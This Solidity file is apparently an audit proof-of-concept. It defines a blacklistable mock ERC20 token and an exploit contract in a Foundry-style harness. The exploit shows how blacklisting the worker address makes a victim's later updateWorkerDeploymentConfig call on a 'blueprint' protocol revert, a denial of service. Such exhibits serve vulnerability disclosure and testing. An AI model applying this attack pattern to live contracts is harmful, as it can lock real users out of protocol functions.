// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "@openzeppelin/contracts/token/ERC20/IERC20.sol";

contract BlacklistToken_9120_L04_r4 is IERC20 {
    mapping(address => uint256) public override balanceOf;
    mapping(address => mapping(address => uint256)) public override allowance;
    mapping(address => bool) public blacklisted;
    uint256 public override totalSupply;

    function mint(address to, uint256 amt) external {
        balanceOf[to] += amt;
        totalSupply += amt;
        emit Transfer(address(0), to, amt);
    }

    function setBlacklisted(address a, bool b) external {
        blacklisted[a] = b;
    }

    function approve(address s, uint256 a) external override returns (bool) {
        allowance[msg.sender][s] = a;
        emit Approval(msg.sender, s, a);
        return true;
    }

    function transfer(address to, uint256 a) external override returns (bool) {
        require(!blacklisted[msg.sender] && !blacklisted[to], "blacklisted");
        balanceOf[msg.sender] -= a;
        balanceOf[to] += a;
        emit Transfer(msg.sender, to, a);
        return true;
    }

    function transferFrom(address f, address t, uint256 a) external override returns (bool) {
        require(!blacklisted[f] && !blacklisted[t], "blacklisted");
        require(allowance[f][msg.sender] >= a, "allowance");
        allowance[f][msg.sender] -= a;
        balanceOf[f] -= a;
        balanceOf[t] += a;
        emit Transfer(f, t, a);
        return true;
    }
}

contract Exploit_9120_L04_r4 is ExhibitHarness {
    BlacklistToken_9120_L04_r4 internal token;
    address internal attacker = address(0xBEEF);
    address internal victim = address(0xCAFE);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(attacker);
        _victim(victim);
        _protocol(address(blueprint));

        token = new BlacklistToken_9120_L04_r4();
        _measureToken(address(token));

        blueprint.addPaymentAddress(address(token));
        blueprint.setCreateAgentTokenCost(address(token), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(token), 100e18);

        token.mint(victim, 1000e18);
        vm.prank(victim);
        token.approve(address(blueprint), type(uint256).max);

        vm.prank(attacker);
        blueprint.setWorkerPublicKey(hex"1234");

        vm.prank(victim);
        bytes32 requestID = blueprint.createAgentWithToken(
            projectId, "proposal", attacker, "server", address(token)
        );

        token.setBlacklisted(attacker, true);

        vm.prank(victim);
        vm.expectRevert();
        blueprint.updateWorkerDeploymentConfig(address(token), projectId, requestID, "newConfig");
    }
}
